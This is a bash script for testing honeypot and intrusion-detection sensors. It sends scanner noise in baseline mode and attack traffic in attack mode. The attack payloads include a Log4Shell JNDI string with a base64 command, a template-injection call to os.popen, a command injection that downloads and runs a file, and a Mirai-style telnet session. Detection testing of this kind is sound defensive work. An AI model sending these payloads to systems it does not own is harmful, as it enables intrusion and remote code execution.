#!/usr/bin/env bash
# Generate attack-like traffic against sensors you own: simulate.sh baseline|attack <ip>...
#   baseline: routine scanner noise (lets the analyzer learn what "normal" looks like)
#   attack:   a known exploit (IDS should name it), an invented one (analyzer should flag it), a shell session, a drop
set -u
mode=${1:?baseline|attack}; shift
for ip in "$@"; do
  if [[ $mode == baseline ]]; then
    for path in / /.env /wp-login.php /.git/config /robots.txt /admin/ /login /cgi-bin/luci /phpmyadmin/ /api/v1/status; do
      for port in 80 8080 8888; do curl -s -m 5 -o /dev/null -A "Mozilla/5.0 zgrab/0.x" "http://$ip:$port$path"; done
    done
    curl -sk -m 5 -o /dev/null "https://$ip:443/"
    for port in 25 110 3389 5900 6379 9200 11211; do nc -z -w 2 "$ip" "$port"; done
    printf 'PING\r\n' | nc -w 2 "$ip" 6379 >/dev/null
    ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 "root@$ip" true 2>/dev/null
  else
    # Known: Log4Shell (ET Open has signatures).
    curl -s -m 5 -o /dev/null -H 'X-Api-Version: ${jndi:ldap://203.0.113.66:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZA==}' "http://$ip:8080/"
    # Invented web exploit over TLS: nothing has a signature for this.
    curl -sk -m 5 -o /dev/null -X POST "https://$ip:8443/vendor/acmewidget/render" -H 'Content-Type: application/json' \
      -d '{"tpl":"{{ self.__init__.__globals__.os.popen(\"id;uname -a\").read() }}","dbg":true}'
    # Invented binary protocol on an odd port.
    printf '\x7fZQ\x01\x00\x00\x10AUTHBYPASS\x00\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90/bin/sh -c id\x00' | nc -w 2 "$ip" 47111 >/dev/null
    # Command injection telling the victim to download a payload (fetcher should try to retrieve it).
    curl -s -m 5 -o /dev/null "http://$ip:8081/cgi-bin/admin.cgi" --data 'ping=1.1.1.1;wget http://example.com/index.html -O /tmp/x;sh /tmp/x'
    # Telnet shell session on cowrie.
    { sleep 2; printf 'root\r\n'; sleep 1; printf 'admin\r\n'; sleep 2; printf 'uname -a; cat /proc/cpuinfo | head -3\r\n'; sleep 1
      printf 'cd /tmp; busybox QZXV; ./qzxv.arm7 selfrep.telnet\r\n'; sleep 2; printf 'exit\r\n'; } | nc -w 12 "$ip" 23 >/dev/null
    # Large upload to a raw port (stored whole as a sample).
    head -c 300000 /dev/urandom | nc -w 3 "$ip" 4444 >/dev/null
  fi
  echo "$mode -> $ip done"
done
